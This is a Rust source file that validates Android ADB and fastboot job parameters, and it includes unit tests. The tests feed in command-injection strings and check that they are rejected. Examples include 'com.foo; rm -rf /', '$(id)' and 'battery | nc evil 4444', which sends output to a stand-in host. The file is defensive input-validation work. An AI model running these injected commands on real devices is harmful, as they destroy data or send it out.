use crate::model::{AndroidJob, AndroidOperation, TransportMode};
use serde::{Deserialize, Serialize};
use std::path::Path;

#[derive(Debug, Clone, Copy, PartialEq, Eq, Serialize, Deserialize)]
pub enum ValidationSeverity {
    Error,
    Warning,
    Info,
}

#[derive(Debug, Clone, PartialEq, Eq, Serialize, Deserialize)]
pub struct ValidationFinding {
    pub severity: ValidationSeverity,
    pub code: String,
    pub message: String,
    pub suggestion: Option<String>,
}

fn is_valid_android_package_id(raw: &str) -> bool {
    if raw.is_empty() || raw.len() > 255 || !raw.contains('.') {
        return false;
    }
    let mut segments = raw.split('.');
    let Some(first) = segments.next() else {
        return false;
    };
    if first.is_empty()
        || !first.chars().next().is_some_and(|c| c.is_ascii_alphabetic())
        || !first.chars().all(|c| c.is_ascii_alphanumeric() || c == '_')
    {
        return false;
    }
    let mut count = 1usize;
    for seg in segments {
        if seg.is_empty() || !seg.chars().all(|c| c.is_ascii_alphanumeric() || c == '_') {
            return false;
        }
        count += 1;
    }
    count >= 2
}

fn is_valid_shell_identifier(raw: &str) -> bool {
    !raw.is_empty()
        && !raw.starts_with('-')
        && raw.len() <= 255
        && raw
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-'))
}

fn is_valid_dumpsys_service(raw: &str) -> bool {
    !raw.is_empty()
        && !raw.starts_with('-')
        && raw.len() <= 255
        && raw
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-' | ':' | '/'))
}

fn is_valid_logcat_buffer(raw: &str) -> bool {
    if raw.is_empty() || raw.len() > 128 {
        return false;
    }
    raw.split(',').all(|seg| {
        matches!(
            seg.to_ascii_lowercase().as_str(),
            "main" | "system" | "radio" | "events" | "crash" | "default" | "all" | "kernel" | "security" | "stats"
        )
    })
}

fn is_valid_logcat_format(raw: &str) -> bool {
    if raw.is_empty() || raw.len() > 128 {
        return false;
    }
    raw.split(',').all(|seg| {
        matches!(
            seg.to_ascii_lowercase().as_str(),
            "brief"
                | "help"
                | "long"
                | "process"
                | "raw"
                | "tag"
                | "thread"
                | "threadtime"
                | "time"
                | "color"
                | "descriptive"
                | "epoch"
                | "monotonic"
                | "nsec"
                | "printable"
                | "uid"
                | "usec"
                | "utc"
                | "year"
                | "zone"
        )
    })
}

fn is_valid_logcat_filter_spec(raw: &str) -> bool {
    if raw.is_empty() || raw.len() > 255 || raw.starts_with('-') {
        return false;
    }
    let (tag, level_opt) = match raw.split_once(':') {
        Some((t, lvl)) => (t, Some(lvl)),
        None => (raw, None),
    };
    let tag_ok = tag == "*"
        || (!tag.is_empty()
            && !tag.starts_with('-')
            && tag
                .chars()
                .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-' | '/' | '$' | '+')));
    let level_ok = match level_opt {
        None => true,
        Some(lvl) => {
            lvl.len() == 1
                && matches!(
                    lvl.as_bytes()[0],
                    b'V' | b'D' | b'I' | b'W' | b'E' | b'F' | b'S' | b'v' | b'd' | b'i' | b'w' | b'e' | b'f' | b's'
                )
        }
    };
    tag_ok && level_ok
}

fn is_safe_local_output_path(raw: &str) -> bool {
    !raw.is_empty() && !raw.starts_with('-') && !raw.chars().any(char::is_control)
}

fn is_valid_device_serial(raw: &str) -> bool {
    !raw.is_empty()
        && !raw.starts_with('-')
        && raw.len() <= 255
        && raw
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '.' | '_' | '-' | ':' | '/'))
}

fn is_valid_compression_algo(raw: &str) -> bool {
    matches!(
        raw.to_ascii_lowercase().as_str(),
        "any" | "none" | "brotli" | "lz4" | "zstd"
    )
}

fn is_valid_fastboot_identifier(raw: &str) -> bool {
    !raw.is_empty()
        && !raw.starts_with('-')
        && raw.len() <= 128
        && raw
            .chars()
            .all(|c| c.is_ascii_alphanumeric() || matches!(c, '_' | '-' | ':' | '.'))
}

fn validate_safe_path(raw: &str, label: &str, out: &mut Vec<ValidationFinding>) {
    let trimmed = raw.trim();
    if !trimmed.is_empty() && (!is_safe_local_output_path(trimmed) || raw.chars().any(char::is_control)) {
        out.push(ValidationFinding {
            severity: ValidationSeverity::Error,
            code: "UNSAFE_PATH_ARG".to_string(),
            message: format!("Unsafe {label} '{trimmed}'; leading '-' flags and control characters are forbidden."),
            suggestion: Some("Provide a valid path without a leading '-' or control characters.".to_string()),
        });
    }
}

fn is_valid_inspect_extra_args(extra_args: &[String]) -> bool {
    if extra_args.iter().any(|a| a.chars().any(char::is_control)) {
        return false;
    }
    let tokens: Vec<&str> = extra_args
        .iter()
        .map(String::as_str)
        .map(str::trim)
        .filter(|s| !s.is_empty())
        .collect();
    let mut i = 0usize;
    while i < tokens.len() {
        match tokens[i] {
            "--format" | "--timeline" => {
                let Some(val) = tokens.get(i + 1) else {
                    return false;
                };
                if val.is_empty() || val.starts_with('-') || val.chars().any(char::is_control) {
                    return false;
                }
                i += 2;
            }
            _ => return false,
        }
    }
    true
}

fn is_boot_critical_partition(part: &str) -> bool {
    matches!(
        part.to_ascii_lowercase().as_str(),
        "bootloader" | "aboot" | "xbl" | "abl" | "radio" | "modem" | "efs"
    )
}

fn warn_if_local_missing(path_str: &str, out: &mut Vec<ValidationFinding>) {
    let trimmed = path_str.trim();
    if !trimmed.is_empty() && !Path::new(trimmed).exists() {
        out.push(ValidationFinding {
            severity: ValidationSeverity::Warning,
            code: "INPUT_FILE_NOT_FOUND".to_string(),
            message: format!("Local input path '{trimmed}' does not currently exist on disk."),
            suggestion: Some("Verify file path before live execution.".to_string()),
        });
    }
}

pub fn validate_job(job: &AndroidJob) -> Vec<ValidationFinding> {
    let mut out = Vec::new();

    // Validate device serial against CLI flag injection / control characters
    let serial_candidate = match &job.transport {
        TransportMode::Serial(s) if !s.trim().is_empty() => Some(s.as_str()),
        _ if !job.serial.trim().is_empty() => Some(job.serial.as_str()),
        _ => None,
    };
    if let Some(raw_serial) = serial_candidate {
        let s = raw_serial.trim();
        if raw_serial.chars().any(char::is_control) || !is_valid_device_serial(s) {
            out.push(ValidationFinding {
                severity: ValidationSeverity::Error,
                code: "INVALID_SERIAL".to_string(),
                message: format!(
                    "Invalid or unsafe device serial '{s}'; leading '-' flags, whitespace, and control characters are forbidden."
                ),
                suggestion: Some("Use a valid ADB/Fastboot serial such as R58M123 or 192.168.1.5:5555.".to_string()),
            });
        }
    }

    // Check transport conflicts
    if !job.serial.trim().is_empty() && matches!(job.transport, TransportMode::Usb | TransportMode::Emulator) {
        out.push(ValidationFinding {
            severity: ValidationSeverity::Warning,
            code: "TRANSPORT_OVERRIDE".to_string(),
            message: "Both a device serial and -d/-e transport mode are set; -d/-e overrides serial.".to_string(),
            suggestion: Some("Set transport mode to Auto when targeting a specific serial (-s).".to_string()),
        });
    }

    // Destructive notice
    if job.is_destructive() {
        out.push(ValidationFinding {
            severity: ValidationSeverity::Warning,
            code: "DESTRUCTIVE_OP".to_string(),
            message: format!(
                "Destructive Android operation: {}",
                job.destructive_reasons().join(", ")
            ),
            suggestion: Some("Run a non-destructive Dry-Run first and verify target serial/partition.".to_string()),
        });
    }

    match job.operation {
        AndroidOperation::InstallApk | AndroidOperation::Sideload | AndroidOperation::RestoreAb => {
            if job.source_path.trim().is_empty() {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "MISSING_INPUT_FILE".to_string(),
                    message: "Local package/archive path is required for this operation.".to_string(),
                    suggestion: Some("Browse or enter a valid local .apk, .zip, or .ab path.".to_string()),
                });
            } else {
                validate_safe_path(&job.source_path, "source_path", &mut out);
                warn_if_local_missing(&job.source_path, &mut out);
            }
        }
        AndroidOperation::InspectArtifact => {
            if job.source_path.trim().is_empty() {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "MISSING_ARTIFACT".to_string(),
                    message: "Artifact file or directory path is required for offline forensic inspection.".to_string(),
                    suggestion: Some("Select an .apk, .ab backup, SQLite .db, XML, or log dump.".to_string()),
                });
            } else {
                validate_safe_path(&job.source_path, "source_path", &mut out);
                if !Path::new(job.source_path.trim()).exists() {
                    out.push(ValidationFinding {
                        severity: ValidationSeverity::Warning,
                        code: "ARTIFACT_NOT_FOUND".to_string(),
                        message: format!("Artifact path '{}' does not currently exist on disk.", job.source_path),
                        suggestion: Some("Verify path spelling or mount location before inspecting.".to_string()),
                    });
                }
            }
            validate_safe_path(&job.target_path, "target_path", &mut out);
        }
        AndroidOperation::Push => {
            if job.source_path.trim().is_empty() || job.target_path.trim().is_empty() {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "MISSING_TRANSFER_PATHS".to_string(),
                    message: "adb push requires both a local source path and a remote destination path.".to_string(),
                    suggestion: Some("Example remote destination: /sdcard/Download/".to_string()),
                });
            } else {
                validate_safe_path(&job.source_path, "source_path", &mut out);
                validate_safe_path(&job.target_path, "target_path", &mut out);
                warn_if_local_missing(&job.source_path, &mut out);
            }
            if let Some(algo) = job
                .transfer_opts
                .compression
                .as_deref()
                .map(str::trim)
                .filter(|s| !s.is_empty())
                && !is_valid_compression_algo(algo)
            {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "INVALID_COMPRESSION".to_string(),
                    message: format!(
                        "Invalid adb transfer compression '{algo}'; expected any, none, brotli, lz4, or zstd."
                    ),
                    suggestion: Some("Use one of: any, none, brotli, lz4, zstd.".to_string()),
                });
            }
        }
        AndroidOperation::Pull => {
            if job.source_path.trim().is_empty() {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "MISSING_REMOTE_PATH".to_string(),
                    message: "adb pull requires a remote Android source path.".to_string(),
                    suggestion: Some("Example remote path: /sdcard/DCIM/Camera".to_string()),
                });
            } else {
                validate_safe_path(&job.source_path, "source_path", &mut out);
            }
            validate_safe_path(&job.target_path, "target_path", &mut out);
            if let Some(algo) = job
                .transfer_opts
                .compression
                .as_deref()
                .map(str::trim)
                .filter(|s| !s.is_empty())
                && !is_valid_compression_algo(algo)
            {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "INVALID_COMPRESSION".to_string(),
                    message: format!(
                        "Invalid adb transfer compression '{algo}'; expected any, none, brotli, lz4, or zstd."
                    ),
                    suggestion: Some("Use one of: any, none, brotli, lz4, zstd.".to_string()),
                });
            }
        }
        AndroidOperation::Bugreport => {
            validate_safe_path(&job.target_path, "target_path", &mut out);
        }
        AndroidOperation::UninstallPackage | AndroidOperation::DisablePackage | AndroidOperation::EnablePackage => {
            let pkg = job.target_path.trim();
            if pkg.is_empty() {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "MISSING_PACKAGE_ID".to_string(),
                    message: "Android application package ID (e.g. com.example.app) is required.".to_string(),
                    suggestion: None,
                });
            } else if !is_valid_android_package_id(pkg) {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "INVALID_PACKAGE_ID".to_string(),
                    message: format!(
                        "Invalid Android package ID '{pkg}'; only dot-separated alphanumeric/underscore identifiers are permitted."
                    ),
                    suggestion: Some("Example: com.example.app".to_string()),
                });
            }
        }
        AndroidOperation::DeviceProps | AndroidOperation::Packages => {
            let target = job.target_path.trim();
            if !target.is_empty() && !is_valid_shell_identifier(target) {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "INVALID_SHELL_IDENTIFIER".to_string(),
                    message: format!(
                        "Unsafe ADB shell identifier '{target}'; shell metacharacters and whitespace are forbidden."
                    ),
                    suggestion: Some("Use only letters, digits, '.', '_', or '-'.".to_string()),
                });
            }
        }
        AndroidOperation::Dumpsys => {
            let target = job.target_path.trim();
            if !target.is_empty() && !is_valid_dumpsys_service(target) {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "INVALID_SHELL_IDENTIFIER".to_string(),
                    message: format!(
                        "Unsafe dumpsys service name '{target}'; shell metacharacters and whitespace are forbidden."
                    ),
                    suggestion: Some("Example: battery, activity, meminfo, or SurfaceFlinger.".to_string()),
                });
            }
        }
        AndroidOperation::Shell => {
            if job.target_path.trim().is_empty() {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "MISSING_SHELL_COMMAND".to_string(),
                    message: "adb shell requires a remote shell command string.".to_string(),
                    suggestion: Some("Example: wm size && getprop ro.build.version.release".to_string()),
                });
            }
        }
        AndroidOperation::BackupAb => {
            out.push(ValidationFinding {
                severity: ValidationSeverity::Info,
                code: "ADB_BACKUP_DEPRECATION".to_string(),
                message: "Android 12+ restricts `adb backup` for apps targeting API 31+ unless debuggable.".to_string(),
                suggestion: Some(
                    "Use Inspect Artifact on existing .ab backups or adb pull on accessible storage.".to_string(),
                ),
            });
            let out_file = job.target_path.trim();
            if !out_file.is_empty() && !is_safe_local_output_path(out_file) {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "INVALID_BACKUP_OUTPUT".to_string(),
                    message: format!(
                        "Unsafe adb backup output path '{out_file}'; leading '-' flags and control characters are forbidden."
                    ),
                    suggestion: Some("Provide a local .ab output file path such as backup.ab.".to_string()),
                });
            }
            for pkg in &job.backup_opts.packages {
                let p = pkg.trim();
                if !p.is_empty() && !is_valid_android_package_id(p) {
                    out.push(ValidationFinding {
                        severity: ValidationSeverity::Error,
                        code: "INVALID_PACKAGE_ID".to_string(),
                        message: format!(
                            "Invalid Android package ID '{p}' in adb backup options; only dot-separated alphanumeric/underscore identifiers are permitted."
                        ),
                        suggestion: Some("Example: com.example.app".to_string()),
                    });
                }
            }
            if !job.backup_opts.all_apps && job.backup_opts.packages.is_empty() {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Warning,
                    code: "EMPTY_BACKUP_SCOPE".to_string(),
                    message: "Neither -all nor specific package IDs are specified for adb backup.".to_string(),
                    suggestion: Some("Enable '-all' or add at least one package name.".to_string()),
                });
            }
        }
        AndroidOperation::Logcat => {
            for buf in &job.logcat_opts.buffers {
                let b = buf.trim();
                if !b.is_empty() && !is_valid_logcat_buffer(b) {
                    out.push(ValidationFinding {
                        severity: ValidationSeverity::Error,
                        code: "INVALID_LOGCAT_OPTION".to_string(),
                        message: format!(
                            "Invalid or unsafe logcat buffer '{b}'; expected known Android buffers (main, system, radio, events, crash, default, all, kernel, security, stats)."
                        ),
                        suggestion: Some("Use standard buffers such as main, system, crash.".to_string()),
                    });
                }
            }
            let fmt = job.logcat_opts.format.trim();
            if !fmt.is_empty() && !is_valid_logcat_format(fmt) {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "INVALID_LOGCAT_OPTION".to_string(),
                    message: format!(
                        "Invalid or unsafe logcat format '{fmt}'; expected standard -v format/modifiers (e.g. threadtime, brief, time, long)."
                    ),
                    suggestion: Some("Use 'threadtime' or another standard logcat -v format.".to_string()),
                });
            }
            for spec in &job.logcat_opts.filter_specs {
                let s = spec.trim();
                if !s.is_empty() && !is_valid_logcat_filter_spec(s) {
                    out.push(ValidationFinding {
                        severity: ValidationSeverity::Error,
                        code: "INVALID_LOGCAT_FILTER".to_string(),
                        message: format!(
                            "Invalid or unsafe logcat filter spec '{s}'; leading '-' flags and shell metacharacters are forbidden."
                        ),
                        suggestion: Some("Use TAG or TAG:LEVEL syntax (e.g. ActivityManager:I, *:S).".to_string()),
                    });
                }
            }
        }
        AndroidOperation::FastbootGetvar => {
            let var = job.target_path.trim();
            if !var.is_empty() && (job.target_path.chars().any(char::is_control) || !is_valid_fastboot_identifier(var))
            {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "INVALID_FASTBOOT_VAR".to_string(),
                    message: format!(
                        "Invalid or unsafe fastboot getvar variable '{var}'; leading '-' flags and control characters are forbidden."
                    ),
                    suggestion: Some("Example: all, current-slot, or product.".to_string()),
                });
            }
        }
        AndroidOperation::FastbootFlash => {
            let raw_part = if !job.fastboot_opts.partition.trim().is_empty() {
                job.fastboot_opts.partition.as_str()
            } else {
                job.target_path.as_str()
            };
            let part = raw_part.trim();
            if part.is_empty() {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "MISSING_PARTITION".to_string(),
                    message: "Target partition name is required for fastboot flash.".to_string(),
                    suggestion: Some("Specify a valid partition such as boot, init_boot, or recovery.".to_string()),
                });
            } else if raw_part.chars().any(char::is_control) || !is_valid_fastboot_identifier(part) {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "INVALID_PARTITION".to_string(),
                    message: format!(
                        "Invalid or unsafe fastboot partition '{part}'; leading '-' flags, whitespace, and control characters are forbidden."
                    ),
                    suggestion: Some("Specify a valid partition such as boot, init_boot, or recovery.".to_string()),
                });
            } else if is_boot_critical_partition(part) {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Warning,
                    code: "CRITICAL_PARTITION_FLASH".to_string(),
                    message: format!(
                        "Partition '{part}' is boot-critical; flashing a corrupt image can hard-brick the device."
                    ),
                    suggestion: Some(
                        "Verify SHA-256 checksum of the image and test `fastboot boot` where supported.".to_string(),
                    ),
                });
            }
            if job.source_path.trim().is_empty() {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "MISSING_IMAGE_FILE".to_string(),
                    message: "Local .img file path is required for fastboot flash.".to_string(),
                    suggestion: None,
                });
            } else {
                validate_safe_path(&job.source_path, "source_path", &mut out);
                warn_if_local_missing(&job.source_path, &mut out);
            }
        }
        AndroidOperation::FastbootBoot => {
            if job.source_path.trim().is_empty() {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "MISSING_IMAGE_FILE".to_string(),
                    message: "Local kernel/boot .img path is required for fastboot boot.".to_string(),
                    suggestion: None,
                });
            } else {
                validate_safe_path(&job.source_path, "source_path", &mut out);
                warn_if_local_missing(&job.source_path, &mut out);
            }
        }
        AndroidOperation::FastbootErase | AndroidOperation::FastbootFormat => {
            let raw_part = if !job.fastboot_opts.partition.trim().is_empty() {
                job.fastboot_opts.partition.as_str()
            } else {
                job.target_path.as_str()
            };
            let part = raw_part.trim();
            if part.is_empty() {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "MISSING_PARTITION".to_string(),
                    message: "Partition name is required for erase/format.".to_string(),
                    suggestion: None,
                });
            } else if raw_part.chars().any(char::is_control) || !is_valid_fastboot_identifier(part) {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "INVALID_PARTITION".to_string(),
                    message: format!(
                        "Invalid or unsafe fastboot partition '{part}'; leading '-' flags, whitespace, and control characters are forbidden."
                    ),
                    suggestion: Some("Specify a valid partition such as cache or userdata.".to_string()),
                });
            } else if is_boot_critical_partition(part) {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Warning,
                    code: "CRITICAL_PARTITION_ERASE".to_string(),
                    message: format!(
                        "Partition '{part}' is boot-critical; erasing or formatting it can render the device unbootable."
                    ),
                    suggestion: Some("Double-check partition name and keep a verified factory image ready.".to_string()),
                });
            }
        }
        AndroidOperation::MobileFileSearch => {
            if let (Some(min), Some(max)) = (job.wpd_opts.min_size, job.wpd_opts.max_size)
                && min > max
            {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "INVALID_SIZE_RANGE".to_string(),
                    message: format!("Minimum size ({min}) cannot exceed maximum size ({max})."),
                    suggestion: Some("Adjust min_size <= max_size.".to_string()),
                });
            }
            for (label, raw_opt) in [
                ("created_after", job.wpd_opts.created_after.as_deref()),
                ("created_before", job.wpd_opts.created_before.as_deref()),
                ("modified_after", job.wpd_opts.modified_after.as_deref()),
                ("modified_before", job.wpd_opts.modified_before.as_deref()),
            ] {
                if let Some(raw) = raw_opt.map(str::trim).filter(|s| !s.is_empty())
                    && chrono::DateTime::parse_from_rfc3339(raw).is_err()
                    && chrono::NaiveDate::parse_from_str(raw, "%Y-%m-%d").is_err()
                {
                    out.push(ValidationFinding {
                        severity: ValidationSeverity::Error,
                        code: "INVALID_DATE_FILTER".to_string(),
                        message: format!("Invalid {label} date filter '{raw}'; use RFC3339 or YYYY-MM-DD."),
                        suggestion: Some("Example: 2026-01-15 or 2026-01-15T00:00:00Z".to_string()),
                    });
                }
            }
            if let Some(dir) = job
                .wpd_opts
                .offline_source_dir
                .as_deref()
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                validate_safe_path(dir, "offline_source_dir", &mut out);
                warn_if_local_missing(dir, &mut out);
            }
            if let Some(dir) = job
                .wpd_opts
                .copy_out_dir
                .as_deref()
                .map(str::trim)
                .filter(|s| !s.is_empty())
            {
                validate_safe_path(dir, "copy_out_dir", &mut out);
            }
            validate_safe_path(&job.source_path, "source_path", &mut out);
            validate_safe_path(&job.target_path, "target_path", &mut out);
        }
        _ => {}
    }

    if job.operation.default_tool() == crate::model::ToolFamily::Fastboot
        && let Some(slot) = job
            .fastboot_opts
            .slot
            .as_deref()
            .map(str::trim)
            .filter(|s| !s.is_empty())
        && !matches!(slot.to_ascii_lowercase().as_str(), "a" | "b" | "all" | "other")
    {
        out.push(ValidationFinding {
            severity: ValidationSeverity::Error,
            code: "INVALID_FASTBOOT_SLOT".to_string(),
            message: format!("Invalid fastboot slot '{slot}'; expected 'a', 'b', 'all', or 'other'."),
            suggestion: Some("Set --slot to 'a', 'b', 'all', or 'other'.".to_string()),
        });
    }

    if job.package_opts.third_party_only && job.package_opts.system_only {
        out.push(ValidationFinding {
            severity: ValidationSeverity::Warning,
            code: "CONFLICTING_PKG_FILTER".to_string(),
            message: "Both third-party (-3) and system (-s) package filters are enabled; -3 takes precedence."
                .to_string(),
            suggestion: Some("Select either Third-Party Only or System Only.".to_string()),
        });
    }

    let has_extra = job.extra_args.iter().any(|a| !a.trim().is_empty());
    let has_raw_ctl_extra = job
        .extra_args
        .iter()
        .any(|a| a.chars().any(|c| matches!(c, '\0' | '\r' | '\n')));
    match job.operation {
        AndroidOperation::Shell => {
            if has_raw_ctl_extra || job.target_path.chars().any(|c| matches!(c, '\0' | '\r' | '\n')) {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "UNSAFE_SHELL_EXTRA_ARGS".to_string(),
                    message: "ADB shell commands and extra_args must not contain NUL or newline control characters."
                        .to_string(),
                    suggestion: Some(
                        "Remove embedded NUL/CR/LF bytes from the shell command or extra_args.".to_string(),
                    ),
                });
            }
        }
        AndroidOperation::InspectArtifact => {
            if (has_extra || has_raw_ctl_extra) && !is_valid_inspect_extra_args(&job.extra_args) {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "DISALLOWED_EXTRA_ARGS".to_string(),
                    message: "Only '--format <value>' and '--timeline <value>' pairs without control characters are permitted in InspectArtifact extra_args."
                        .to_string(),
                    suggestion: Some("Remove arbitrary extra_args or use structured forensic options.".to_string()),
                });
            }
        }
        AndroidOperation::DeviceProps
        | AndroidOperation::Packages
        | AndroidOperation::UninstallPackage
        | AndroidOperation::DisablePackage
        | AndroidOperation::EnablePackage
        | AndroidOperation::Dumpsys
        | AndroidOperation::Logcat
        | AndroidOperation::BackupAb => {
            if has_extra || has_raw_ctl_extra {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "UNSAFE_SHELL_EXTRA_ARGS".to_string(),
                    message:
                        "Unvalidated extra_args are not permitted on structured ADB shell/package/logcat/backup operations."
                            .to_string(),
                    suggestion: Some(
                        "Use structured operation options or explicit `adb shell` with confirmation.".to_string(),
                    ),
                });
            }
        }
        _ => {
            if has_extra || has_raw_ctl_extra {
                out.push(ValidationFinding {
                    severity: ValidationSeverity::Error,
                    code: "DISALLOWED_EXTRA_ARGS".to_string(),
                    message: format!(
                        "Unvalidated extra_args are not permitted on structured operation {:?}.",
                        job.operation
                    ),
                    suggestion: Some("Use typed operation options instead of raw extra_args.".to_string()),
                });
            }
        }
    }

    if job.dry_run {
        out.push(ValidationFinding {
            severity: ValidationSeverity::Info,
            code: "DRY_RUN_ACTIVE".to_string(),
            message: "Dry-Run pre-flight mode active: no device state will be modified.".to_string(),
            suggestion: None,
        });
    }

    out
}

#[cfg(test)]
mod tests {
    use super::*;
    use crate::model::ToolFamily;

    #[test]
    fn flags_missing_flash_inputs_and_critical_partitions() {
        let mut job = AndroidJob {
            tool: ToolFamily::Fastboot,
            operation: AndroidOperation::FastbootFlash,
            ..Default::default()
        };
        job.fastboot_opts.partition = "bootloader".to_string();
        let findings = validate_job(&job);
        assert!(findings.iter().any(|f| f.code == "CRITICAL_PARTITION_FLASH"));
        assert!(findings.iter().any(|f| f.code == "MISSING_IMAGE_FILE"));
        assert!(findings.iter().any(|f| f.code == "DESTRUCTIVE_OP"));
    }

    #[test]
    fn warns_on_critical_erase_invalid_slot_and_missing_local_input() {
        let mut erase = AndroidJob {
            tool: ToolFamily::Fastboot,
            operation: AndroidOperation::FastbootErase,
            ..Default::default()
        };
        erase.fastboot_opts.partition = "efs".to_string();
        erase.fastboot_opts.slot = Some("c".to_string());
        let erase_findings = validate_job(&erase);
        assert!(erase_findings.iter().any(|f| f.code == "CRITICAL_PARTITION_ERASE"));
        assert!(erase_findings.iter().any(|f| f.code == "INVALID_FASTBOOT_SLOT"));

        let install = AndroidJob {
            tool: ToolFamily::Adb,
            operation: AndroidOperation::InstallApk,
            source_path: r"Z:\does_not_exist\missing_demo_12345.apk".to_string(),
            ..Default::default()
        };
        let inst_findings = validate_job(&install);
        assert!(
            inst_findings
                .iter()
                .any(|f| f.code == "INPUT_FILE_NOT_FOUND" && f.severity == ValidationSeverity::Warning)
        );
    }

    #[test]
    fn validates_wpd_size_range_and_date_filters() {
        let mut job = AndroidJob {
            tool: ToolFamily::Wpd,
            operation: AndroidOperation::MobileFileSearch,
            ..Default::default()
        };
        job.wpd_opts.min_size = Some(10_000);
        job.wpd_opts.max_size = Some(100);
        job.wpd_opts.created_after = Some("not-a-date".to_string());
        let findings = validate_job(&job);
        assert!(findings.iter().any(|f| f.code == "INVALID_SIZE_RANGE"));
        assert!(findings.iter().any(|f| f.code == "INVALID_DATE_FILTER"));
    }

    #[test]
    fn blocks_adb_shell_command_injection_and_extra_args() {
        let mut disable = AndroidJob {
            tool: ToolFamily::Adb,
            operation: AndroidOperation::DisablePackage,
            target_path: "com.foo; rm -rf /sdcard/*".to_string(),
            ..Default::default()
        };
        let findings = validate_job(&disable);
        assert!(
            findings
                .iter()
                .any(|f| f.code == "INVALID_PACKAGE_ID" && f.severity == ValidationSeverity::Error)
        );

        disable.target_path = "com.example.valid".to_string();
        disable.extra_args = vec!["; id".to_string()];
        let extra_findings = validate_job(&disable);
        assert!(
            extra_findings
                .iter()
                .any(|f| f.code == "UNSAFE_SHELL_EXTRA_ARGS" && f.severity == ValidationSeverity::Error)
        );

        let props = AndroidJob {
            tool: ToolFamily::Adb,
            operation: AndroidOperation::DeviceProps,
            target_path: "ro.build.version.release && whoami".to_string(),
            ..Default::default()
        };
        assert!(
            validate_job(&props)
                .iter()
                .any(|f| f.code == "INVALID_SHELL_IDENTIFIER" && f.severity == ValidationSeverity::Error)
        );

        // Packages, EnablePackage, Dumpsys, UninstallPackage injection + extra_args
        let pkgs = AndroidJob {
            tool: ToolFamily::Adb,
            operation: AndroidOperation::Packages,
            target_path: "com.foo;id".to_string(),
            ..Default::default()
        };
        assert!(
            validate_job(&pkgs)
                .iter()
                .any(|f| f.code == "INVALID_SHELL_IDENTIFIER" && f.severity == ValidationSeverity::Error)
        );

        let enable = AndroidJob {
            tool: ToolFamily::Adb,
            operation: AndroidOperation::EnablePackage,
            target_path: "com.foo$(id)".to_string(),
            ..Default::default()
        };
        assert!(
            validate_job(&enable)
                .iter()
                .any(|f| f.code == "INVALID_PACKAGE_ID" && f.severity == ValidationSeverity::Error)
        );

        let dumpsys = AndroidJob {
            tool: ToolFamily::Adb,
            operation: AndroidOperation::Dumpsys,
            target_path: "battery | nc evil 4444".to_string(),
            ..Default::default()
        };
        assert!(
            validate_job(&dumpsys)
                .iter()
                .any(|f| f.code == "INVALID_SHELL_IDENTIFIER" && f.severity == ValidationSeverity::Error)
        );

        let mut uninstall = AndroidJob {
            tool: ToolFamily::Adb,
            operation: AndroidOperation::UninstallPackage,
            target_path: "com.foo; rm -rf /".to_string(),
            ..Default::default()
        };
        assert!(
            validate_job(&uninstall)
                .iter()
                .any(|f| f.code == "INVALID_PACKAGE_ID" && f.severity == ValidationSeverity::Error)
        );
        uninstall.target_path = "com.example.valid_app".to_string();
        uninstall.extra_args = vec!["; id".to_string()];
        assert!(
            validate_job(&uninstall)
                .iter()
                .any(|f| f.code == "UNSAFE_SHELL_EXTRA_ARGS" && f.severity == ValidationSeverity::Error)
        );

        // Leading dash flags rejected as identifiers
        let dash_prop = AndroidJob {
            tool: ToolFamily::Adb,
            operation: AndroidOperation::DeviceProps,
            target_path: "-Z".to_string(),
            ..Default::default()
        };
        assert!(
            validate_job(&dash_prop)
                .iter()
                .any(|f| f.code == "INVALID_SHELL_IDENTIFIER" && f.severity == ValidationSeverity::Error)
        );

        // Valid identifiers pass without validation errors
        for (op, target) in [
            (AndroidOperation::DeviceProps, "ro.build.version.release"),
            (AndroidOperation::Packages, "com.example"),
            (AndroidOperation::DisablePackage, "com.example.app_1"),
            (AndroidOperation::EnablePackage, "com.example.app_1"),
            (AndroidOperation::UninstallPackage, "com.example.app_1"),
            (AndroidOperation::Dumpsys, "SurfaceFlinger"),
        ] {
            let valid = AndroidJob {
                tool: ToolFamily::Adb,
                operation: op,
                target_path: target.to_string(),
                ..Default::default()
            };
            let errs: Vec<_> = validate_job(&valid)
                .into_iter()
                .filter(|f| f.severity == ValidationSeverity::Error)
                .collect();
            assert!(errs.is_empty(), "{op:?} with '{target}' unexpectedly errored: {errs:?}");
        }
    }

    #[test]
    fn validates_logcat_and_backup_options_and_rejects_injection() {
